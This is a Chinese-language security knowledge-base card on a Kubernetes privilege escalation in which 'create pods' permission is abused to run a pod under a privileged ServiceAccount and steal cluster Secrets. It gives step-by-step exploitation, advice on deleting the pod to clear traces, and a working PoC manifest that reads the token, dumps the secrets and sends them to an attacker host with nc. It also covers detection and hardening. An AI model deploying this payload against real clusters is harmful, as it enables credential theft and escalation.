---
id: cloud-k8s-rbac-create-pods-hot-pod-sa-token-secret
title: create pods 权限创建 hot pod：指定高权限 ServiceAccount 自动挂载令牌窃取 Secret
type: scenario
domain: cloud
path: cloud/k8s
technique: k8s-rbac-create-pods-hot-pod-sa-impersonation
aliases:
- hot pod 窃取凭据
- create pods 继承 ServiceAccount
- automountServiceAccountToken 滥用
- 任意 serviceAccountName 提权
- K8s 热 Pod
tags:
- kubernetes
- rbac
- create-pods
- serviceaccount
- token
- secret
- credential-theft
- privilege-escalation
severity: high
confidence: high
status: verified
cve: []
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V819
  verified_at: '2026-11-15T14:06:00+08:00'
  notes: '已对照原文核对：原文 get/list/watch secrets 章节的 hot pod 手法（namespace kube-system、serviceAccountName bootstrap-signer、automountServiceAccountToken: true、hostNetwork: true、挂载令牌后 nc 外带）与卡片 PoC 一致，bootstrap-signer 默认 secrets get/list/watch 的 RoleBinding 见原文截图；dedup top 候选为 create secrets 铸造 token / get/list secrets 直读，触发权限不同非重复。未验证点：原文仅图文描述，未展示 hot pod 实际运行与回传结果。'
---

## 一句话结论

在命名空间内拥有 `create pods` 权限的攻击者，可以在 Pod 模板中把 `serviceAccountName` 指定为该命名空间内任意 ServiceAccount，并保持 `automountServiceAccountToken: true`，让 Pod 以该 SA 的身份运行并拿到其挂载令牌；若该 SA 绑定了 secrets 读取权限，攻击者即可在自己的 Pod 内列出并外带所有目标 Secret，实现从“只能建 Pod”到“凭据窃取/提权”的跨越。

## 原理

- RBAC 对 `pods` 的 `create` 授权只判断“能否创建 Pod”，并不限制 Pod 使用哪个 ServiceAccount；默认准入控制也不校验调用者是否有 `use` 或读取目标 SA 的权限（除非额外部署了策略）。
- kubelet 创建 Pod 时会按 `spec.serviceAccountName` 准备该 SA 的令牌，并默认挂载到 `/var/run/secrets/kubernetes.io/serviceaccount/token`；令牌的权限边界就是该 SA 被绑定的 Role/ClusterRole。
- 因此 `create pods` 实际等价于“以命名空间内任意 SA 的身份运行任意代码”的能力。攻击者自己的身份可能只有 create pods，但命名空间里常存在系统控制器 SA（例如 `kube-system` 下的 `bootstrap-signer`，默认拥有 secrets 的 get/list/watch），把它们写进 Pod 即可继承其权限。
- Pod 内进程可以用挂载的 token 调用 apiserver 读取 Secret，base64 解码后得到数据库口令、其它 SA 的 token、证书私钥等；随后通过 `nc`、HTTP 或 DNS 把结果带外。
- Pod 是短生命周期的，用完即删，不会像容器逃逸那样依赖某个长期存在的业务容器；攻击路径完全在 API 层，不需要节点权限。

## 触发条件

- 当前身份对某命名空间有 `create pods`（或 `*` 的 create）权限。
- 目标命名空间存在值得继承的高权限 SA；或目标 Secret 与可创建 Pod 的命名空间一致。
- 集群准入策略未限制 `serviceAccountName`、`automountServiceAccountToken`、`hostNetwork` 等字段。
- Pod 允许出网（或使用 hostNetwork）以便带外；secrets 读取权限在 SA 绑定范围内有效。

## 利用步骤

1. 枚举当前身份的权限，确认可创建 Pod 的命名空间；若可读 SA/RoleBinding，筛出拥有 secrets get/list/watch 的 SA（如 `kube-system/bootstrap-signer`）。
2. 在目标命名空间创建 Pod，指定该 `serviceAccountName`，保持 `automountServiceAccountToken: true`；为便于回传可加 `hostNetwork: true`。
3. Pod 内读取 `/var/run/secrets/kubernetes.io/serviceaccount/token`，用 `curl -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api/v1/namespaces/<ns>/secrets` 拉取 Secret。
4. 将结果通过 `nc` 或 HTTP 回传到攻击者监听端；base64 解码 Secret，提取数据库口令、高权 SA token、云凭据等。
5. 用拿到的凭据切换身份继续横向，或直接创建挂载宿主机根目录的特权 Pod；完成后删除 hot pod 清理痕迹。

## PoC

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: hot-pod
  namespace: kube-system
spec:
  serviceAccountName: bootstrap-signer     # 继承该 SA 的 secrets get/list/watch
  automountServiceAccountToken: true
  hostNetwork: true
  restartPolicy: Never
  containers:
  - name: c
    image: alpine
    command: ["/bin/sh", "-c"]
    args:
    - |
      apk add --no-cache curl >/dev/null 2>&1
      TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
      curl -sk -H "Authorization: Bearer $TOKEN" \
        https://kubernetes.default.svc/api/v1/namespaces/kube-system/secrets > /tmp/secrets.json
      nc <attacker-ip> 4444 < /tmp/secrets.json
```

创建后从攻击者监听端口接收 Secret 列表，或直接在 Pod 日志中查看结果；亦可 `kubectl exec` 进 Pod 手动执行。

## 变体与关联

- 变体：除 secrets 外，任何绑定到该 SA 的权限都可继承，如 create pods（递归扩散）、create clusterrolebindings、get nodes/proxy 等；若 SA 有特权，还可配合 privileged/hostPath 直接逃逸。
- 变体：`serviceAccountName` 也可指向 `default` SA，若其被误绑高权限角色同样有效。
- 与 create secrets 铸造 SA token 的区别：本卡不需要 secrets 写权限，只靠 create pods 继承已有 SA 身份，适用面更广。
- 关联：[[cloud-k8s-create-sa-token-secret-privesc]]（为任意 SA 铸造 token）、[[cloud-k8s-k8s-rbac-secret-read]]（拿到 SA 后的 Secret 读取）、[[cloud-k8s-workload-compromise-identity-expansion-privileged-pod]]（身份链式扩张）、[[cloud-k8s-k8s-pod-sa-token-rbac-enumeration]]（前置权限枚举）。

## 检测与防御

- 检测：审计日志中 Pod create 事件的 `serviceAccountName` 是否为调用者常用 SA；普通用户/业务 SA 创建使用系统控制器 SA 的 Pod 属高危异常。
- 检测：同一 SA token 从 Pod 网络发起对 secrets 的 list/get；Pod 创建后短时间内出现大量 Secret 读取与出网连接。
- 检测：`automountServiceAccountToken: true` + `hostNetwork: true` + 系统 SA 的组合；及时发现并删除异常 Pod。
- 防御：收紧 `create pods` 权限，禁止普通用户/业务 SA 对其不拥有的命名空间创建 Pod；对 `serviceAccountName` 做准入策略限制（只允许指定 SA 或禁止系统 SA）。
- 防御：为系统 SA 使用最小权限，不给 `bootstrap-signer` 之类的控制器 SA 过宽 secrets 权限；默认关闭不需要的 `automountServiceAccountToken`。
- 加固：启用 Pod Security Admission/OPA/Kyverno 限制 hostNetwork 与敏感 SA 使用；监控 SA token 的异常调用来源。
